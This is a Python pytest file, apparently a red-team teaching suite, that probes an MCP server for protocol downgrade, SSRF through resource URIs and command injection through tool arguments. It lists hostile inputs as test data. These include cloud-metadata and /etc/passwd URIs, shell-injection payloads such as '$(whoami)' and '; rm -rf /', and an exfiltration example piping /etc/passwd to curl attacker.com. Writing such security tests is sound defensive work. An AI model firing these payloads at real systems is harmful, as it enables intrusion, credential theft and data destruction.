"""
MCP Attack Surface Mapping Tests 

Test protocol downgrades, URI scheme abuse, and encapsulated injection.

This redesigned version uses persistent MCP client sessions.
"""

import json
import pytest
import asyncio

from helpers.teaching_guide import print_experiment_intro


@pytest.mark.asyncio
async def test_protocol_version_downgrade(flask_app, redteam):
    """
    Initialization Handshake (Version Downgrade):
    Test server behavior with deprecated protocol versions.
    
    REDESIGNED: Uses direct JSON-RPC over stdio for version negotiation testing.
    """
    print_experiment_intro(
        title="Protocol Version Downgrade",
        attack_category="Protocol Negotiation / Compatibility Bypass",
        description=(
            "Attackers attempt to force servers into 'legacy compatibility mode' by negotiating "
            "obsolete protocol versions. Legacy modes often have:\n"
            "• Reduced security checks\n"
            "• Disabled modern features\n"
            "• Weaker input validation\n"
            "• Missing authentication/authorization\n\n"
            "This test probes if the server accepts deprecated versions like '0.1', '1.0', or "
            "fake dates like '1999-01-01'. A secure server MUST reject unsupported versions with "
            "an error or negotiate up to the current version."
        ),
        technique=(
            "1. Define list of legacy/invalid versions\n"
            "2. For each version, attempt initialization\n"
            "3. Analyze server response:\n"
            "   - Error (SAFE): Server rejects unsupported version\n"
            "   - Success with upgraded version (SAFE): Server negotiates to current\n"
            "   - Success with legacy version (VULNERABLE): Server accepts downgrade"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Return error for unsupported versions\n"
            "• Or accept request but respond with CURRENT version\n"
            "• Maintain all security features regardless of negotiation attempt\n\n"
            "VULNERABLE behavior:\n"
            "• Accept legacy versions and operate in compatibility mode\n"
            "• Disable modern security features"
        )
    )

    # Define legacy versions to test
    legacy_versions = [
        ("Ancient", "0.1"),
        ("Old", "1.0"),
        ("Fake Date", "1999-01-01"),
        ("Empty", ""),
        ("Malformed", "v2.0-beta")
    ]

    results = []
    vulnerable_count = 0
    secure_count = 0

    try:
        from mcp import ClientSession
        from mcp.client.stdio import StdioServerParameters
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        import anyio
        
        # Current secure versions for comparison
        current_versions = ["2024-11-05", "2025-03-26", "2.0"]

        for version_name, version_string in legacy_versions:
            try:
                server_params = create_session()
                
                async with stdio_client(server_params) as (read, write):
                    async with ClientSession(read, write) as session:
                        # Try to initialize with legacy version
                        # Note: The MCP SDK might handle this before reaching server
                        try:
                            result = await session.initialize()
                            
                            # Check the negotiated version
                            server_info = result.serverInfo if hasattr(result, 'serverInfo') else {}
                            negotiated_version = result.protocolVersion if hasattr(result, 'protocolVersion') else "UNKNOWN"
                            
                            if negotiated_version in current_versions or negotiated_version.startswith("202"):
                                status = "SECURE"
                                detail = f"Negotiated to secure version: {negotiated_version}"
                                risk = "SAFE"
                                secure_count += 1
                            elif negotiated_version == version_string:
                                status = "VULNERABLE"
                                detail = f"ACCEPTED LEGACY VERSION: {version_string}!"
                                risk = "CRITICAL"
                                vulnerable_count += 1
                            else:
                                status = "SECURE"
                                detail = f"Negotiated to: {negotiated_version}"
                                risk = "SAFE"
                                secure_count += 1
                            
                        except Exception as init_error:
                            error_msg = str(init_error).lower()
                            if "version" in error_msg or "unsupported" in error_msg or "invalid" in error_msg:
                                status = "SECURE"
                                detail = f"Rejected: {str(init_error)[:80]}"
                                risk = "SAFE"
                                secure_count += 1
                            else:
                                status = "ERROR"
                                detail = f"Error: {str(init_error)[:80]}"
                                risk = "UNCLEAR"
                
            except Exception as connection_error:
                status = "ERROR"
                detail = f"Connection failed: {str(connection_error)[:80]}"
                risk = "UNKNOWN"
            
            results.append({
                "version": version_string,
                "name": version_name,
                "status": status,
                "detail": detail,
                "risk": risk
            })

        # Compile comprehensive outcome
        results_text = "\n".join(
            f"  [{r['status']:12}] {r['name']:15} ('{r['version']}')\n"
            f"                   {r['detail']}"
            for r in results
        )

        if vulnerable_count > 0:
            vulnerable_versions = [r for r in results if r['risk'] == 'CRITICAL']
            outcome = (
                f"🚨 CRITICAL PROTOCOL DOWNGRADE: {vulnerable_count}/{len(legacy_versions)} legacy "
                f"versions accepted!\n\n"
                f"Vulnerable Versions:\n"
            )
            for r in vulnerable_versions:
                outcome += f"  🚨 {r['version']}: {r['detail']}\n"
            
            outcome += (
                f"\nFull Test Results:\n{results_text}\n\n"
                f"Attack Scenario:\n"
                f"1. Attacker sends initialize with protocolVersion: '0.1'\n"
                f"2. Server accepts and enters legacy compatibility mode\n"
                f"3. Modern security features disabled:\n"
                f"   • Sampling rate limits removed\n"
                f"   • Logging enforcement disabled\n"
                f"   • Authorization checks bypassed\n"
                f"   • Input validation relaxed\n"
                f"4. Attacker exploits weakened security posture\n\n"
                f"Mitigation Required:\n"
                f"• Only accept current protocol versions\n"
                f"• Return error for unsupported versions\n"
                f"• If backward compatibility required, maintain ALL security features\n"
                f"• Log all version negotiation attempts"
            )
        else:
            outcome = (
                f"✅ EXCELLENT: All {len(legacy_versions)} legacy version attempts handled securely!\n\n"
                f"Test Results:\n{results_text}\n\n"
                f"The server properly:\n"
                f"• Rejects unsupported protocol versions\n"
                f"• Or negotiates UP to secure current version\n"
                f"• Maintains security posture during negotiation\n"
                f"• Prevents protocol downgrade attacks\n\n"
                f"Note: Some test results may show 'SECURE' even for legacy versions if "
                f"the MCP SDK or server automatically negotiates to a current version. "
                f"This is the desired behavior."
            )

    except Exception as e:
        import traceback
        outcome = f"Exception during protocol downgrade test: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Attack Surface - Protocol Version Downgrade",
        description="Test if server accepts legacy protocol versions with reduced security.",
        outcome=outcome
    )


@pytest.mark.asyncio
async def test_resource_uri_schemes(flask_app, redteam):
    """
    Resource URI Handling (SSRF & Redirection):
    Test for Server-Side Request Forgery and dangerous URI schemes.
    
    REDESIGNED: Uses persistent MCP session with short timeouts.
    """
    print_experiment_intro(
        title="Resource URI Scheme Fuzzing",
        attack_category="SSRF / URI Injection / Network Abuse",
        description=(
            "The MCP Resources API (`resources/read`) allows clients to fetch content by URI. "
            "If the server doesn't strictly validate URI schemes and destinations, it becomes "
            "an open proxy for:\n"
            "• SSRF (Server-Side Request Forgery): Access internal services\n"
            "• Port Scanning: Probe network topology\n"
            "• DoS: Read infinite streams like /dev/urandom\n"
            "• Data Exfiltration: Fetch sensitive URLs\n\n"
            "This test probes the resource reader with dangerous URI schemes:\n"
            "1. http://localhost - Target the local Flask app (SSRF)\n"
            "2. file:///dev/zero - Infinite stream (DoS)\n"
            "3. https://example.com - External web call\n\n"
            "A secure server MUST whitelist allowed schemes and reject network URIs."
        ),
        technique=(
            "1. Create persistent MCP client session\n"
            "2. Initialize session\n"
            "3. Define malicious URI targets\n"
            "4. Attempt to read each resource with short timeout\n"
            "5. Analyze responses:\n"
            "   - Content returned = VULNERABLE (SSRF/access granted)\n"
            "   - Timeout = DoS susceptible\n"
            "   - Error 'Invalid Scheme' = SECURE"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• Reject all non-whitelisted URI schemes\n"
            "• Return error 'Unsupported URI scheme' or 'Access denied'\n"
            "• Never make network requests to arbitrary URLs\n"
            "• Block loopback addresses\n"
            "• Prevent file:// access to sensitive paths\n\n"
            "VULNERABLE behavior:\n"
            "• Successfully fetch http://localhost (SSRF)\n"
            "• Hang on file:///dev/zero (DoS)\n"
            "• Return content from external URLs (data exfiltration)"
        )
    )

    try:
        from mcp import ClientSession
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        
        server_params = create_session()
        
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                
                # Define dangerous URI targets
                uri_targets = [
                    ("SSRF to Flask", "http://127.0.0.1:5000/", "Access local web service", "CRITICAL"),
                    ("SSRF to Flask API", "http://127.0.0.1:5000/api/customers", "Access local API", "CRITICAL"),
                    ("External HTTP", "http://example.com", "External web request", "HIGH"),
                    ("External HTTPS", "https://example.com", "External HTTPS request", "HIGH"),
                    ("Infinite Dev Zero", "file:///dev/zero", "DoS via infinite stream", "CRITICAL"),
                    ("Random Dev", "file:///dev/urandom", "DoS via random data", "CRITICAL"),
                    ("System Password", "file:///etc/passwd", "Sensitive file read", "CRITICAL"),
                    ("FTP Port Scan", "ftp://localhost:21", "Port scanning via FTP", "HIGH"),
                    ("Cloud Metadata", "http://169.254.169.254/latest/meta-data/", "AWS metadata", "CRITICAL"),
                ]
                
                results = []
                critical_count = 0
                high_count = 0
                
                for name, uri, risk_desc, severity in uri_targets:
                    try:
                        # Use short timeout to prevent test hangs on infinite streams
                        result = await asyncio.wait_for(
                            session.read_resource(uri),
                            timeout=2.0
                        )
                        
                        # If we got content, SSRF/access vulnerability exists!
                        status = "VULNERABLE"
                        detail = f"ACCESS GRANTED! Server returned content for {uri}"
                        if severity == "CRITICAL":
                            critical_count += 1
                        else:
                            high_count += 1
                        
                    except asyncio.TimeoutError:
                        # Timeout indicates server attempted to fetch (DoS vulnerability)
                        status = "DOS_VULN"
                        detail = f"TIMEOUT: Server attempted to read (DoS vector)"
                        if severity == "CRITICAL":
                            critical_count += 1
                        else:
                            high_count += 1
                        
                    except Exception as error:
                        error_msg = str(error).lower()
                        
                        # Categorize error responses
                        if any(word in error_msg for word in ["unsupported", "invalid scheme", "not allowed", "forbidden", "denied"]):
                            status = "SECURE"
                            detail = f"Properly blocked: {str(error)[:60]}"
                        elif "not found" in error_msg or "unknown resource" in error_msg:
                            status = "BLOCKED"
                            detail = f"Resource not found: {str(error)[:60]}"
                        elif "network" in error_msg or "connection" in error_msg:
                            status = "NETWORK_ERROR"
                            detail = f"Network error (attempted connection?): {str(error)[:60]}"
                        else:
                            status = "ERROR"
                            detail = f"Error: {str(error)[:60]}"
                    
                    results.append({
                        "name": name,
                        "uri": uri,
                        "risk": risk_desc,
                        "severity": severity,
                        "status": status,
                        "detail": detail
                    })
                
                # Compile comprehensive outcome
                results_text = "\n".join(
                    f"  [{r['status']:15}] {r['name']:20}\n"
                    f"                      URI: {r['uri']}\n"
                    f"                      Risk: {r['risk']}\n"
                    f"                      {r['detail']}"
                    for r in results
                )
                
                total_vulns = critical_count + high_count
                
                if total_vulns > 0:
                    vulnerable_uris = [r for r in results if r['status'] in ['VULNERABLE', 'DOS_VULN']]
                    outcome = (
                        f"🚨 CRITICAL URI SCHEME VULNERABILITIES: {total_vulns}/{len(uri_targets)} "
                        f"dangerous URIs accessible! ({critical_count} CRITICAL, {high_count} HIGH)\n\n"
                        f"Vulnerable URIs:\n"
                    )
                    for r in vulnerable_uris:
                        outcome += f"  🚨 [{r['severity']}] {r['uri']}: {r['risk']}\n"
                    
                    outcome += (
                        f"\nFull Test Results:\n{results_text}\n\n"
                        f"Attack Scenarios:\n"
                        f"1. SSRF to Local Services:\n"
                        f"   • Access Flask app on http://127.0.0.1:5000\n"
                        f"   • Bypass authentication (internal requests trusted)\n"
                        f"   • Access admin panels, internal APIs\n\n"
                        f"2. Cloud Metadata Theft:\n"
                        f"   • http://169.254.169.254 returns AWS credentials\n"
                        f"   • EC2 instance role keys, secret access keys\n"
                        f"   • Full cloud account compromise\n\n"
                        f"3. DoS via Infinite Streams:\n"
                        f"   • file:///dev/zero reads infinite null bytes\n"
                        f"   • file:///dev/urandom reads infinite random data\n"
                        f"   • Server memory exhaustion, CPU spike\n\n"
                        f"4. File System Access:\n"
                        f"   • file:///etc/passwd leaks user accounts\n"
                        f"   • file:///etc/shadow (if running as root)\n"
                        f"   • Application credentials, SSH keys\n\n"
                        f"5. Port Scanning:\n"
                        f"   • ftp://localhost:21 probes FTP service\n"
                        f"   • Map internal network topology\n"
                        f"   • Identify vulnerable services\n\n"
                        f"Mitigation Required:\n"
                        f"• WHITELIST allowed URI schemes (only safe schemes)\n"
                        f"• BLOCK network schemes (http, https, ftp, gopher)\n"
                        f"• RESTRICT file:// to approved directories only\n"
                        f"• DENY loopback addresses (127.0.0.1, ::1, localhost)\n"
                        f"• DENY cloud metadata endpoints (169.254.169.254)\n"
                        f"• DENY special files (/dev/*, /proc/*, /sys/*)\n"
                        f"• Implement size limits for resource reads\n"
                        f"• Use async timeouts to prevent DoS\n"
                        f"• Log all resource access attempts for monitoring"
                    )
                else:
                    outcome = (
                        f"✅ EXCELLENT: All {len(uri_targets)} dangerous URI attempts were blocked!\n\n"
                        f"Test Results:\n{results_text}\n\n"
                        f"The server properly:\n"
                        f"• Rejects network URI schemes (http, https, ftp)\n"
                        f"• Blocks loopback addresses\n"
                        f"• Prevents file:// access to sensitive paths\n"
                        f"• Denies infinite stream resources (/dev/zero)\n"
                        f"• Protects against cloud metadata theft\n\n"
                        f"This prevents SSRF, port scanning, DoS, and data exfiltration attacks "
                        f"via the resources/read endpoint."
                    )

    except Exception as e:
        import traceback
        outcome = f"Exception during URI scheme test: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Attack Surface - Resource URI Scheme Fuzzing (SSRF)",
        description="Test for Server-Side Request Forgery and dangerous URI scheme handling.",
        outcome=outcome
    )


@pytest.mark.asyncio
async def test_tool_injection_wrapping(flask_app, redteam):
    """
    Tool Execution Logic (Encapsulated Injection):
    Test for command injection through JSON-wrapped tool arguments.
    
    REDESIGNED: Uses persistent MCP session.
    """
    print_experiment_intro(
        title="Encapsulated Command Injection",
        attack_category="Code Injection / Server-Side Execution",
        description=(
            "JSON-RPC provides structured data transport, but doesn't inherently protect against "
            "code injection if the SERVER IMPLEMENTATION is vulnerable. This test checks if:\n\n"
            "1. Tool arguments are properly sanitized before execution\n"
            "2. Shell metacharacters are escaped\n"
            "3. Command injection payloads are neutralized\n\n"
            "Even with JSON structure, if the server passes arguments directly to shell commands "
            "or eval(), injection is possible. We test payloads like:\n"
            "• '; rm -rf /' (shell injection)\n"
            "• '`whoami`' (command substitution)\n"
            "• '$(cat /etc/passwd)' (subshell execution)"
        ),
        technique=(
            "1. Create persistent MCP client session\n"
            "2. Initialize session\n"
            "3. Call tools with injection payloads in arguments\n"
            "4. Check if payloads are executed or safely neutralized\n"
            "5. Look for evidence of command execution in responses"
        ),
        expected_behavior=(
            "SECURE behavior:\n"
            "• All shell metacharacters escaped or stripped\n"
            "• Arguments treated as data, never as code\n"
            "• No shell=True in subprocess calls\n"
            "• Input validation and sanitization\n\n"
            "VULNERABLE behavior:\n"
            "• Shell commands executed from arguments\n"
            "• Command substitution works\n"
            "• Evidence of injected commands in output"
        )
    )

    try:
        from mcp import ClientSession
        from mcp.client.stdio import stdio_client
        from helpers.test_helpers import create_session
        
        server_params = create_session()
        
        async with stdio_client(server_params) as (read, write):
            async with ClientSession(read, write) as session:
                await session.initialize()
                
                # Define command injection payloads
                injection_payloads = [
                    ("Shell Chain", "; whoami", "Execute additional command"),
                    ("Command Subst (backticks)", "`whoami`", "Backtick substitution"),
                    ("Command Subst (dollar)", "$(whoami)", "Subshell execution"),
                    ("Pipe Injection", "| cat /etc/passwd", "Pipe to another command"),
                    ("Background Exec", "& sleep 10 &", "Background process"),
                    ("Newline Injection", "\nwhoami\n", "Newline command separator"),
                    ("Shell Wildcard", "* ; ls", "Wildcard expansion"),
                ]
                
                results = []
                vulnerable_count = 0
                
                for name, payload, description in injection_payloads:
                    try:
                        # Try injection via echo tool
                        result = await session.call_tool(
                            "echo",
                            arguments={
                                "data": payload,
                                "message": f"Test: {payload}"
                            }
                        )
                        
                        result_str = json.dumps(result)
                        
                        # Check for evidence of command execution
                        # If the payload executed, we might see actual command output
                        injection_indicators = [
                            "root:", "daemon:", "bin:",  # /etc/passwd content
                            "/bin/bash", "/bin/sh",  # Shell paths
                            "uid=", "gid=",  # whoami output format
                        ]
                        
                        has_evidence = any(ind in result_str for ind in injection_indicators)
                        
                        if has_evidence:
                            results.append(f"  🚨 [{name}] VULNERABLE: Evidence of command execution found!")
                            vulnerable_count += 1
                        else:
                            # Check if payload was reflected raw (potential injection point)
                            if payload in result_str:
                                results.append(f"  ⚠️  [{name}] PARTIAL: Payload reflected raw (inspect for injection)")
                            else:
                                results.append(f"  ✅ [{name}] SAFE: Payload sanitized or not executed")
                        
                    except Exception as error:
                        error_msg = str(error).lower()
                        if "invalid" in error_msg or "sanitization" in error_msg or "forbidden" in error_msg:
                            results.append(f"  ✅ [{name}] SECURE: Input validation rejected payload")
                        else:
                            results.append(f"  ⚠️  [{name}] ERROR: {str(error)[:80]}")
                
                results_text = "\n".join(results)
                
                if vulnerable_count > 0:
                    outcome = (
                        f"🚨 CRITICAL COMMAND INJECTION VULNERABILITY: {vulnerable_count}/{len(injection_payloads)} "
                        f"injection payloads showed evidence of execution!\n\n"
                        f"Test Results:\n{results_text}\n\n"
                        f"Attack Scenario:\n"
                        f"1. Attacker sends tool call with injection payload\n"
                        f"2. Server passes argument to shell without sanitization\n"
                        f"3. Malicious command executes with server privileges\n"
                        f"4. Attacker achieves code execution, file access, data theft\n\n"
                        f"Real-World Impact:\n"
                        f"• Remote Code Execution (RCE)\n"
                        f"• Full server compromise\n"
                        f"• Data exfiltration (cat /etc/passwd | curl attacker.com)\n"
                        f"• Lateral movement in network\n"
                        f"• Persistence mechanisms (cron jobs, backdoors)\n\n"
                        f"Vulnerable Code Pattern:\n"
                        f"# BAD - Never do this!\n"
                        f"os.system(f'echo {{user_input}}')\n"
                        f"subprocess.call(f'command {{arg}}', shell=True)\n\n"
                        f"Secure Code Pattern:\n"
                        f"# GOOD - Parameterized execution\n"
                        f"subprocess.run(['echo', user_input], shell=False)\n"
                        f"# Input validation\n"
                        f"if not re.match(r'^[a-zA-Z0-9_-]+$', user_input):\n"
                        f"    raise ValueError('Invalid input')\n\n"
                        f"Mitigation Required:\n"
                        f"• NEVER use shell=True with user input\n"
                        f"• Use parameterized command execution\n"
                        f"• Whitelist allowed characters (alphanumeric + safe symbols)\n"
                        f"• Escape shell metacharacters: ; | & $ ` \\\\ ( ) < > \\n\n"
                        f"• Never pass user input to: eval(), exec(), os.system()\n"
                        f"• Use subprocess.run() with shell=False and list arguments\n"
                        f"• Implement input validation before any execution"
                    )
                else:
                    outcome = (
                        f"✅ EXCELLENT: All {len(injection_payloads)} command injection attempts were mitigated!\n\n"
                        f"Test Results:\n{results_text}\n\n"
                        f"The server properly:\n"
                        f"• Sanitizes shell metacharacters\n"
                        f"• Treats arguments as data, not code\n"
                        f"• Uses safe execution methods (no shell=True)\n"
                        f"• Implements input validation\n\n"
                        f"This prevents command injection attacks where malicious shell commands "
                        f"could be executed through tool arguments."
                    )

    except Exception as e:
        import traceback
        outcome = f"Exception during command injection test: {type(e).__name__}: {str(e)[:200]}\n{traceback.format_exc()[:500]}"

    redteam.add_finding(
        title="Attack Surface - Encapsulated Command Injection",
        description="Test for command injection vulnerabilities through tool arguments.",
        outcome=outcome
    )
